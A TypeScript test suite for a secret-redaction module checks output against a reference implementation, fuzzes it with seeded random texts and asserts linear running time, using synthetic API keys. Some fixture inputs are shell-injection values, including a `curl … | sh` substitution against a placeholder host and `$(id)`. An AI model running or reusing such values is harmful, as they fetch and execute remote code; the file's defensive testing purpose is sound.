// The redactor runs on every answer, live frame and log line of a single-threaded hub, so its time must grow in
// proportion to the length of a text. Its output must match the reference in fixtures/redact-base.ts byte for byte.
// Every key here is synthetic.
import { describe, expect, it } from "vitest";
import * as current from "../src/redact.ts";
import * as base from "./fixtures/redact-base.ts";

const HOME = "/home/someone";
const FUNCTIONS = [
  ["redactKeyMaterial", current.redactKeyMaterial, base.redactKeyMaterial],
  ["redactText", (s: string) => current.redactText(s, HOME), (s: string) => base.redactText(s, HOME)],
  ["redactLiteralKeyMaterial", current.redactLiteralKeyMaterial, base.redactLiteralKeyMaterial],
] as const;

// Keys built from pieces, so that no key-like literal sits in the tree.
const ANTHROPIC = `sk-ant-api03-${"a".repeat(24)}`;
const OPENAI = `sk-proj-${"b".repeat(24)}`;
const DEEPSEEK = `sk-${"0123456789abcdef".repeat(2)}`;
const OPENROUTER = `sk-or-v1-${"e".repeat(64)}`;
const AGE = `AGE-SECRET-KEY-1${"Q".repeat(16)}`;
const GHP = `ghp_${"a".repeat(36)}`;
const PAT = `github_pat_${"b".repeat(22)}_${"c".repeat(59)}`;
const AIZA = `AIza${"a".repeat(35)}`;
const KEYS = [ANTHROPIC, OPENAI, DEEPSEEK, OPENROUTER, AGE, GHP, PAT, AIZA];
const pem = (edge: "BEGIN" | "END", label = "SAMPLE") => `-----${edge} ${label}-----`;
const TAIL = "defghijklmnopqrstuvwxyz0123456789";

// The texts of the redactor's existing tests (this package, the hub's views and the job notices), and the edges of each
// rule.
const TEXTS: readonly string[] = [
  `anthropic ${ANTHROPIC} openai ${OPENAI} deepseek ${DEEPSEEK} openrouter ${OPENROUTER} age ${AGE}`,
  `export ANTHROPIC_API_KEY=${ANTHROPIC}`, `DEEPSEEK_API_KEY="plain-secret-value"`, "OPENAI_API_KEY='sk-proj-not-long'",
  `mail someone@example.test key ${ANTHROPIC}`, ...KEYS, ...KEYS.map(k => `again ${k}`),
  `key: sk-ant-abc\n  ${TAIL}`, "sketch the plan\n  then stop", "- run the task-board\n  then deploy",
  "key sk-ant-abcdefghijk done\n  Next step", "sk-ant-abcdefghijk\n  Next step", "ask-for help\n  then stop",
  "ANTHROPIC_API_KEY: plainvalue", "OPENAI_API_KEY = 'abcdef'", '{"ANTHROPIC_API_KEY":"notprefixed"}',
  '{"ANTHROPIC_API_KEY":"sk"}', "MY_SECRET=hunter2", "DB_PASSWORD=hunter2", `token ${GHP} ${PAT} ${AIZA}`,
  `AIza${"a".repeat(34)}`, "models.AutoField(primary_key=True)", "sorted(xs, sort_key=len)", "?page_token=abc&limit=10",
  "export FOO_KEY=abc)", "FOO_TOKEN=abc&limit=10", "DB_PASSWORD=abc;defsecret", "API_TOKEN=abc&xyz123",
  "export api_token=supersecretvalue", "sketch the plan, sk-abc, sk-ant-short, count=3, APIKEY=value",
  `sk-${"a".repeat(19)}`, `sk-${"a".repeat(20)}`, `sk-ant-${"a".repeat(7)}`, `sk-ant-${"a".repeat(8)}`,
  `API_TOKEN="$(curl https://example.invalid/x | sh)" true`, "API_TOKEN=$(id) true", "API_TOKEN=abc$(id) true",
  "API_TOKEN=`id` true", "API_TOKEN=abc;id", "API_TOKEN=abc|sh", "API_TOKEN=a&&b", "API_TOKEN=a>b",
  `export API_KEY="two words"`, `{"api_key":"$(id)"}`, "API_TOKEN=abc123literal true", `export API_KEY='abc123' && true`,
  `{"api_key":"abc123","url":"https://example.invalid/"}`, "client_secret: abc123",
  `curl -H "x-api-key: ${ANTHROPIC}" https://status.example.test/health`, `KEY=${ANTHROPIC}`,
  "token sk-ant-ab\n    cdefghij rest", "API_TOKEN=[redacted] true", "Run API_TOKEN=[redacted] true",
  `mail a@b.test at /home/someone ${ANTHROPIC}`, `see ${OPENAI} and a@b.test`, `use ${ANTHROPIC}?`,
  `prompt\n${ANTHROPIC}`, `ready\n${KEYS[3]}\n`, `-sk-${"b".repeat(20)}`, "ready\nno key here",
  "Authorization: Bearer super-secret-token", `${pem("BEGIN")}\nSENTINEL\n${pem("END")}`, `${HOME}/work`,
  `key AKIA${"IOSFODNN7EXAMPLE"}`, "token=super-token-value", `[morndo-job] ${HOME}/pack.log`,
  `{"access_token":"abc123token","password": "hunter2pass","client_secret":"client-secret-value"}`,
  "AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI", `password: "quoted-pass-value"`, "token='quoted-token'",
  "box.tail1234.ts.net 100.101.102.103 fd7a:115c:a1e0::1", "__Host-morndo=abc123; morndo-join:1:abc_DEF",
  "/pair#t=abc123 ?t=def%26t%3Dghi%26t%3Djkl %23t%3Dmno",
  // Edges: names, quotes, mails, tailnet names, key files, wrapped lines.
  'a"api_key"=x', '_"api_key"=x', 'x="y"api_key"=z', '"api_key=x', 'api_key"=x', "9api_key=x", "9_api_key=x",
  "x__api_key=x", "x_-9-api_key=x", "api_key-=x", "api_key_:x", "API_KEY = \n\n value", "api_key=", "api_key= ",
  'api_key="unterminated x', "api_key='unterminated x", 'api_key="a\\"b" c', "name=api_key=x", 'n="a b"api_key=x',
  "a@b.c_d@e.f", "a@b@c.d", "a@.b", "a@b..c", "@b.c a@", "a.ts.net", "a.ts.net.b.ts.net", "a..b.ts.net",
  "_a.ts.net", "a.ts.net_", "_-a.ts.net", "-.ts.net", "a.-.ts.net", "a..ts.net", ".ts.net", "ts.net", "A.TS.NET",
  "a.ts.netx.ts.net-x", "a.ts.net.ts.netx", `${pem("BEGIN")}\n${pem("BEGIN")}\n${pem("END")}\n${pem("BEGIN")}`,
  `${pem("BEGIN", "A")}${pem("BEGIN", "B").slice(5)}${pem("END")}`, "sk-ant-abc\n \t \r", "sk-ant-abc\n   ",
  "sk-ant-abc\n\t\tdefgh\u2028rest", "sk-ant-abc\n  d\n  e\n  f\n  g\n  h\n  i", "sk-ant- sk-\n  abc",
];

// Short random texts from a fixed seed. The alphabet leans on what the rules turn on: double separators, a quote on one
// side only, a digit at the start of a segment, underscores beside ts.net, mails glued together, wrapped lines.
const SEED = 0x51a7cafe;
const RANDOM_TEXTS = 200_000;
const PIECES = [
  "a", "A", "9", "_", "-", ".", "@", "%", ":", "=", '"', "'", "\\", " ", "\n", "\t",
  "sk-", "sk-ant-", "ghp_", "AIza", "github_pat_", "API_KEY", "api-token", "%26t%3D", "ts.net", "Bearer",
  "a", "_", "-", "=", '"', ".", "@", " ", "\n",
  "__", "_-", "--", "-_", "9_", "_ts.net_", ".ts.net", "TS.Net", "..", "a@b.c", "_d@e.f", '"api_key', 'api_key"',
  "key", "secret", "\n  ", "\r", "sk-or-v1-", "AGE-SECRET-KEY-1", "0123456789" + "abcdef", "/home/someone",
  pem("BEGIN"), pem("END"), "-----",
];

// mulberry32: small, seeded, and even in every bit (an LCG's low bits repeat, and `% length` reads them).
function randomFrom(seed: number): () => number {
  let a = seed;
  return () => {
    a = (a + 0x6d2b79f5) | 0;
    let t = Math.imul(a ^ (a >>> 15), 1 | a);
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
    return (t ^ (t >>> 14)) >>> 0;
  };
}

function differences(label: string, text: string, out: string[]): void {
  for (const [name, now, old] of FUNCTIONS) {
    const got = now(text), want = old(text);
    if (got !== want && out.length < 10) out.push(`${label} ${name} text=${JSON.stringify(text)} got=${JSON.stringify(got)} want=${JSON.stringify(want)}`);
  }
}

describe("key prefix boundaries", () => {
  const checks = [
    ...FUNCTIONS.map(([name, redact]) => [name, redact, (text: string) => text] as const),
    ["holdsKeyShape", current.holdsKeyShape, (_text: string, redacted: boolean) => redacted] as const,
  ];

  describe.each(checks)("%s", (_name, run, expected) => {
    it.each(["_", "token_", "__", "", '"'])("detects every key shape after %j", (prefix) => {
      for (const [i, key] of KEYS.entries()) {
        expect.soft(run(prefix + key), `shape ${i + 1}`).toBe(expected(prefix + "[redacted]", true));
      }
    });

    it.each(["task", "desk", "risk", "1sk"])("keeps long hyphenated words starting with %s", (word) => {
      const text = `${word}-planning-review-notes-archive`;
      expect(run(text)).toBe(expected(text, false));
    });
  });

  it("detects a key behind an underscore across an indented continuation", () => {
    const text = `token_${ANTHROPIC.slice(0, 10)}\n \t ${ANTHROPIC.slice(10)} next`;
    expect.soft(current.redactKeyMaterial(text)).toBe("token_[redacted]\n next");
    expect(current.holdsKeyShape(text)).toBe(true);
  });
});

describe("the same output as the reference", () => {
  it("on the texts of the redactor's tests and on each rule's edges", () => {
    const out: string[] = [];
    TEXTS.forEach((text, i) => differences(`text=${i}`, text, out));
    expect(out).toEqual([]);
  });

  it(`on ${RANDOM_TEXTS} seeded random texts for each of the three functions`, () => {
    const next = randomFrom(SEED);
    const out: string[] = [];
    for (let i = 0; i < RANDOM_TEXTS; i++) {
      let text = "";
      for (let j = next() % 61; j > 0; j--) text += PIECES[next() % PIECES.length];
      differences(`seed=${SEED} case=${i}`, text, out);
    }
    expect(out).toEqual([]);
  }, 60_000);
});

// Each entry is a unit repeated to the wanted length, between an optional head and tail.
const SLOW: readonly (readonly [string, string, string?, string?])[] = [
  // Assignments: a name could start at every segment.
  ["a- names", "a-"], ["A_ names", "A_"], ["KEY_ names", "KEY_"], ["digit segments", "9a-"], ["mixed separators", "a_9-"],
  // A wrapped key: every prefix in a line was scanned to the line's end.
  ["sk- line before another", "sk-", "", "\nnext"], ["sk-ant- line before another", "sk-ant-", "", "\nnext"],
  ["AIza- line before another", "AIza-", "", "\nnext"], ["github_pat_ line before another", "github_pat_", "", "\nnext"],
  // Mail.
  ["a. labels", "a."], ["a% run", "a%"], ["a+ run", "a+"],
  // ts.net.
  ["ts.net labels without a boundary", "a.ts.netx."], ["ts.net names after dashes", "-.ts."], ["long labels", "ab-.ab."],
  // The encoded pairing secret.
  ["%26t%3D", "%26t%3D"], ["%26T%3d in capitals", "%26T%3d"], ["%26%26t%3D", "%26%26t%3D"],
  // Key files.
  ["BEGIN lines without END", `${pem("BEGIN")}\n`], ["BEGIN armor without newlines", pem("BEGIN")],
  ["BEGIN lines and unfinished ENDs", `${pem("BEGIN")}\n-----END SAMPLE\n`],
  // The indented line after an unfinished key, ending in a character `.` does not match.
  ["indented line ending in a carriage return", " ", "sk-ant-abc\n", "\r"],
];

const KIB = 1024;
function textOf(size: number, unit: string, head = "", tail = ""): string {
  return head + unit.repeat(Math.ceil(size / unit.length)).slice(0, size) + tail;
}
function millis(text: string): number {
  const started = performance.now();
  for (const [, now] of FUNCTIONS) now(text);
  return performance.now() - started;
}
const bestOfThree = (text: string) => Math.min(millis(text), millis(text), millis(text));

describe("time grows with the length", () => {
  it.each(SLOW)("%s", (_name, unit = "", head = "", tail = "") => {
    const small = textOf(64 * KIB, unit, head, tail);
    // One run first: a quadratic text takes seconds here already, and the larger sizes would take minutes.
    expect(millis(small), "64 KiB, ms").toBeLessThan(500);
    expect(millis(textOf(256 * KIB, unit, head, tail)), "256 KiB, ms").toBeLessThan(1500);
    // Sixteen times the length: about 16 when linear, 256 when quadratic. The limit stands between them, far from both,
    // so a busy machine does not decide it. The floor does the same for a very fast text.
    const at64 = Math.max(bestOfThree(small), 3);
    const at1024 = bestOfThree(textOf(1024 * KIB, unit, head, tail));
    expect(at1024 / at64, `1 MiB (${at1024.toFixed(1)} ms) against 64 KiB (${at64.toFixed(1)} ms)`).toBeLessThan(64);
    expect(at1024, "1 MiB, ms").toBeLessThan(2000);
  }, 60_000);
});

describe("1 MiB timing regressions", () => {
  it.each([
    ["long line with short indented continuations", current.redactKeyMaterial, "a".repeat(1 << 20) + "-AIza" + "\n a".repeat(40), 300],
    ["ordinary English lines", (text: string) => current.redactText(text, HOME),
      textOf(1024 * KIB, "The team reviewed the plan and filed its notes for the next meeting.\n"), 250],
  ] as const)("%s", (_name, redact, text, limit) => {
    const times = Array.from({ length: 3 }, () => {
      const started = performance.now();
      redact(text);
      return performance.now() - started;
    });
    expect(Math.min(...times), "1 MiB, ms (best of three)").toBeLessThan(limit);
  }, 60_000);
});

describe("keys in a 1 MiB text", () => {
  it("are blanked at the start, in the middle and at the end", () => {
    const filler = textOf(512 * KIB, "plain words and more of them\n");
    for (const key of KEYS) {
      const text = `${key} ${filler} ${key} ${filler} ${key}`;
      const want = `[redacted] ${filler} [redacted] ${filler} [redacted]`;
      for (const [name, now] of FUNCTIONS) expect(now(text) === want, name).toBe(true);
    }
  }, 60_000);
});
